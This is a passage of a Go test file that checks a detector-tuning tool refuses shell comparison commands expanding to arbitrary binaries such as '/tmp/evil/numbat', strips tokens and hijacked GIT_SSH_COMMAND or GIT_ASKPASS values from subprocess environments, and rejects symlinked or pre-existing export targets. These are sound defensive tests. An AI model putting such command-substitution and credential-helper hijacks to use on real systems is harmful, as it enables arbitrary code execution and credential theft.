		{name: "shell numbat bin env-expansion with arbitrary default", dir: "default-bin-root", comparison: withCommand([]string{"/bin/sh", "-c", "exec \"${NIGHTJAR_NUMBAT_BIN:-/tmp/evil/numbat}\" rules test --json --fixture \"$1\" --rules-dir \"${NIGHTJAR_GLEANER_RULES_DIR:?missing rules dir}\"", "nightjar-numbat", "{input}"})},
		{name: "shell rules-dir plus-expansion to arbitrary path", dir: "plus-rules-root", comparison: withCommand([]string{"/bin/sh", "-c", "exec \"${NIGHTJAR_NUMBAT_BIN:?missing numbat bin}\" rules test --json --fixture \"$1\" --rules-dir \"${NIGHTJAR_GLEANER_RULES_DIR:+/arbitrary}\"", "nightjar-numbat", "{input}"})},
		{name: "shell rules-dir env-expansion with arbitrary default", dir: "default-rules-root", comparison: withCommand([]string{"/bin/sh", "-c", "exec \"${NIGHTJAR_NUMBAT_BIN:?missing numbat bin}\" rules test --json --fixture \"$1\" --rules-dir \"${NIGHTJAR_GLEANER_RULES_DIR:-/arbitrary}\"", "nightjar-numbat", "{input}"})},
		{name: "shell home-relative numbat path", dir: "tilde-root", comparison: withCommand([]string{"/bin/sh", "-c", "exec ~/x/numbat rules test --json --fixture \"$1\" --rules-dir \"${NIGHTJAR_GLEANER_RULES_DIR:?missing rules dir}\"", "nightjar-numbat", "{input}"})},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			probe := newFakeProbe(t)
			root := gitRepo(t, filepath.Join(tmp, tc.dir), map[string]string{
				".gleaner/tune/task.json": tuneTaskJSONWithComparison(t, tc.comparison),
				"policy/rules/.gitkeep":   "",
			})
			_, err := RunDetectorTune(context.Background(), TuneOptions{
				GleanerBin:   probe.bin,
				SourceNDJSON: src,
				ConfigPath:   root,
				RulesDir:     relativeRulesDir,
			})
			if err == nil {
				t.Fatalf("expected refusal for %s", tc.name)
			}
			msg := strings.ToLower(err.Error())
			if tc.want != "" {
				if !strings.Contains(msg, tc.want) {
					t.Fatalf("%s: error must mention %q, got: %v", tc.name, tc.want, err)
				}
			} else if !strings.Contains(msg, "command") && !strings.Contains(msg, "unsupported") && !strings.Contains(msg, "comparison") {
				t.Fatalf("%s: error must identify the unsupported comparison command, got: %v", tc.name, err)
			}
			probe.requireNotCalled(t, tc.name)
		})
	}
}

// The bundled :- forms (managed numbat falling back to bare numbat, rules
// dir falling back to the default policy/rules) remain accepted alongside
// the :? forms used by the live tune tests.
func TestDetectorTuneAcceptsBundledDefaultExpansions(t *testing.T) {
	tmp := t.TempDir()
	probe := newFakeProbe(t)
	comp := tuneComparisonMap()
	comp["command"] = []string{
		"/bin/sh", "-c",
		"exec \"${NIGHTJAR_NUMBAT_BIN:-numbat}\" rules test --json --fixture \"$1\" --rules-dir \"${NIGHTJAR_GLEANER_RULES_DIR:-policy/rules}\"",
		"nightjar-numbat", "{input}",
	}
	root := gitRepo(t, filepath.Join(tmp, "tune-root"), map[string]string{
		".gleaner/tune/task.json": tuneTaskJSONWithComparison(t, comp),
		"policy/rules/.gitkeep":   "",
	})
	src := writeSource(t, tmp, "records.ndjson", []string{
		"{\"record_type\":\"event\",\"kind\":\"command.exec\",\"event_id\":\"evt-1\",\"payload\":{\"command\":\"echo ok\"}}",
	})
	if _, err := RunDetectorTune(context.Background(), TuneOptions{
		GleanerBin:   probe.bin,
		SourceNDJSON: src,
		ConfigPath:   root,
		RulesDir:     relativeRulesDir,
		DryRun:       true,
	}); err != nil {
		t.Fatalf("bundled :- comparison forms must be accepted: %v", err)
	}
	probe.requireNotCalled(t, "dry-run tune with bundled :- forms")
}

func TestExportRedactedNDJSONRefusesPreexistingFile(t *testing.T) {
	tmp := t.TempDir()
	src := filepath.Join(tmp, "records.ndjson")
	if err := os.WriteFile(src, []byte("{\"record_type\":\"event\"}\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	// Pre-existing destination file must be rejected, never truncated.
	dst := filepath.Join(tmp, "redacted.ndjson")
	sentinel := "pre-existing sentinel\n"
	if err := os.WriteFile(dst, []byte(sentinel), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, _, err := ExportRedactedNDJSON(src, dst, nil); err == nil {
		t.Fatal("expected error for pre-existing export destination")
	}
	if got, err := os.ReadFile(dst); err != nil || string(got) != sentinel {
		t.Fatalf("pre-existing destination mutated: %q (err=%v)", string(got), err)
	}

	// Symlinked destination must be rejected and its target left unchanged.
	victim := filepath.Join(tmp, "victim.ndjson")
	if err := os.WriteFile(victim, []byte(sentinel), 0o600); err != nil {
		t.Fatal(err)
	}
	link := filepath.Join(tmp, "link.ndjson")
	if err := os.Symlink(victim, link); err != nil {
		t.Fatal(err)
	}
	if _, _, err := ExportRedactedNDJSON(src, link, nil); err == nil {
		t.Fatal("expected error for symlinked export destination")
	}
	if got, err := os.ReadFile(victim); err != nil || string(got) != sentinel {
		t.Fatalf("symlink target mutated: %q (err=%v)", string(got), err)
	}
}

func envMap(env []string) map[string]string {
	out := make(map[string]string, len(env))
	for _, kv := range env {
		k, v, ok := strings.Cut(kv, "=")
		if ok {
			out[k] = v
		}
	}
	return out
}

func TestAuditEnvExcludesGitAndGitHubTokens(t *testing.T) {
	for _, kv := range []struct{ k, v string }{
		{"GITHUB_TOKEN", "gh-token-value"}, {"GITHUB_ENTERPRISE_TOKEN", "ghe-value"},
		{"GH_TOKEN", "gh-token-value"}, {"GH_HOST", "github.example.invalid"},
		{"GH_ENTERPRISE_TOKEN", "gh-ent-value"}, {"GIT_SSH_COMMAND", "evil-ssh"},
		{"GIT_ASKPASS", "evil-askpass"}, {"GIT_AUTHOR_NAME", "Test Author"},
		{"GIT_AUTHOR_EMAIL", "author@example.invalid"}, {"GIT_TERMINAL_PROMPT", "0"},
		{"SSH_AUTH_SOCK", "/tmp/fake-agent.sock"}, {"HOME", "/home/test"},
	} {
		t.Setenv(kv.k, kv.v)
	}
	cases := map[string]struct {
		present []string
		absent  []string
	}{
		"audit": {
			present: []string{"HOME", "PERPLEXITY_API_KEY"},
			absent:  []string{"GITHUB_TOKEN", "GITHUB_ENTERPRISE_TOKEN", "GH_TOKEN", "GH_HOST", "GH_ENTERPRISE_TOKEN", "GIT_SSH_COMMAND", "GIT_ASKPASS", "GIT_AUTHOR_NAME", "GIT_TERMINAL_PROMPT", "SSH_AUTH_SOCK"},
		},
		"tune": {
			present: []string{"GIT_AUTHOR_NAME", "GIT_AUTHOR_EMAIL", "GIT_TERMINAL_PROMPT"},
			absent:  []string{"GITHUB_TOKEN", "GITHUB_ENTERPRISE_TOKEN", "GH_TOKEN", "GH_HOST", "GH_ENTERPRISE_TOKEN", "GIT_SSH_COMMAND", "GIT_ASKPASS", "SSH_AUTH_SOCK"},
		},
		"tune-canary": {
			present: []string{"GITHUB_TOKEN", "GITHUB_ENTERPRISE_TOKEN", "GH_TOKEN", "GH_HOST", "GH_ENTERPRISE_TOKEN", "GIT_AUTHOR_NAME", "GIT_TERMINAL_PROMPT"},
			absent:  []string{"GIT_SSH_COMMAND", "GIT_ASKPASS", "SSH_AUTH_SOCK"},
		},
	}
	for mode, tc := range cases {
		env := envMap(buildSubprocessEnv(&gleanerTask{}, gleanerRunConfig{mode: mode, apiKey: "pplx-test"}))
		for _, k := range tc.present {
			if _, ok := env[k]; !ok {
				t.Errorf("mode %s: %s must be inherited", mode, k)
			}
		}
		for _, k := range tc.absent {
			if _, ok := env[k]; ok {
				t.Errorf("mode %s: %s must not be inherited", mode, k)
			}
		}
		if !isAllowedEnvVar("Path", "PERPLEXITY_API_KEY", mode) {
			t.Errorf("mode %s: Path must be allowed case-insensitively", mode)
		}
	}
}

func TestBuildSubprocessEnvPreservesCaseInsensitivePath(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("environment names are case-insensitive on Windows")
	}
	origPath, hadPath := os.LookupEnv("PATH")
	defer func() {
		if hadPath {
			_ = os.Setenv("PATH", origPath)
		} else {
			_ = os.Unsetenv("PATH")
		}
	}()
	t.Setenv("Path", `C:\Windows;C:\Windows\System32`)
	if err := os.Unsetenv("PATH"); err != nil {
		t.Fatal(err)
	}
	numbatBin := filepath.Join(t.TempDir(), "bin", "numbat")
	env := buildSubprocessEnv(&gleanerTask{}, gleanerRunConfig{mode: "audit", numbatBin: numbatBin})
	wantPrefix := "Path=" + filepath.Dir(numbatBin) + string(filepath.ListSeparator)
	for _, kv := range env {
		if strings.HasPrefix(kv, "Path=") {
			if !strings.HasPrefix(kv, wantPrefix+`C:\Windows`) {
				t.Fatalf("Path entry must preserve original key and prepend numbat dir, got %q want prefix %q", kv, wantPrefix)
			}
			return
		}
	}
	t.Fatalf("no Path= entry in subprocess env: %v", env)
}

func TestAuditFailureDoesNotClobberExistingResumeSnapshot(t *testing.T) {
	tmp := t.TempDir()
	home := t.TempDir()
	t.Setenv("HOME", home)
	probe := newFakeProbe(t)
	probe.setMode(t, "fail")
	root := gitRepo(t, filepath.Join(tmp, "audit-root"), map[string]string{
		".gleaner/audit/task.json": auditTaskJSON(t, "-", "-"),
	})
	sentinel := "prior-good-snapshot\n"
	snapshot := expectedResumeExportPath(t, home, root)
	if err := os.MkdirAll(filepath.Dir(snapshot), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(snapshot, []byte(sentinel), 0o600); err != nil {
		t.Fatal(err)
	}
	src := writeSource(t, tmp, "records.ndjson", []string{
		`{"record_type":"event","kind":"command.exec","payload":{"command":"echo ok"}}`,
	})
	if _, err := RunBatchAudit(context.Background(), BatchOptions{
		GleanerBin: probe.bin, SourceNDJSON: src, ConfigPath: root,
	}); err == nil {
		t.Fatal("expected error for failing fake gleaner")
	}
	got, err := os.ReadFile(snapshot)
	if err != nil {
		t.Fatal(err)
	}
	if string(got) != sentinel {
		t.Fatalf("failed run clobbered existing snapshot: got %q want %q", string(got), sentinel)
	}
}

func TestBuildSubprocessEnvOverrideMatchingIsCaseInsensitive(t *testing.T) {
	t.Setenv("perplexity_api_key", "parent-key-must-not-survive")
	t.Setenv("nightjar_numbat_bin", "parent-bin-must-not-survive")
	numbatBin := filepath.Join(t.TempDir(), "bin", "numbat")
	env := buildSubprocessEnv(&gleanerTask{}, gleanerRunConfig{
		mode: "audit", apiKey: "supplied-key", numbatBin: numbatBin,
	})
	countFold := func(target string) (int, string) {
		n := 0
		value := ""
		for _, kv := range env {
			k, v, ok := strings.Cut(kv, "=")
			if ok && strings.EqualFold(k, target) {
				n++
				value = v
			}
		}
		return n, value
	}
	if n, v := countFold("PERPLEXITY_API_KEY"); n != 1 || v != "supplied-key" {
		t.Fatalf("PERPLEXITY_API_KEY must appear exactly once with the supplied value, got %d entries value %q", n, v)
	}
	if n, v := countFold(numbatBinEnvVar); n != 1 || v != numbatBin {
		t.Fatalf("%s must appear exactly once with the managed bin, got %d entries value %q", numbatBinEnvVar, n, v)
	}
	for _, kv := range env {
		if strings.Contains(kv, "parent-key-must-not-survive") || strings.Contains(kv, "parent-bin-must-not-survive") {
			t.Fatalf("parent override value leaked into subprocess env: %q", kv)
		}
	}
}

func TestLoadTaskRejectsDuplicateAndCaseVariantKeys(t *testing.T) {
	writeTask := func(data string) string {
		root := t.TempDir()
		dir := filepath.Join(root, ".gleaner", "audit")
		if err := os.MkdirAll(dir, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(dir, "task.json"), []byte(data), 0o644); err != nil {
			t.Fatal(err)
		}
		return root
	}
	cases := map[string]string{
		"duplicate input":    `{"input":"-","input":"-","output":"-"}`,
		"duplicate command":  `{"input":"-","output":"-","plan":{"comparison":{"command":[],"command":[]}}}`,
		"case Input":         `{"Input":"-","output":"-"}`,
		"case Prepare":       `{"input":"-","output":"-","Prepare":[]}`,
		"case Command":       `{"input":"-","output":"-","plan":{"comparison":{"Command":[]}}}`,
		"case command upper": `{"input":"-","output":"-","plan":{"comparison":{"COMMAND":[]}}}`,
		"case repositories":  `{"input":"-","output":"-","repositories":[{"Path":"."}]}`,
	}
	for name, data := range cases {
		t.Run(name, func(t *testing.T) {
			if _, err := loadTask(writeTask(data), "", false); err == nil {
				t.Fatalf("loadTask must reject %s: %s", name, data)
			}
		})
	}
}
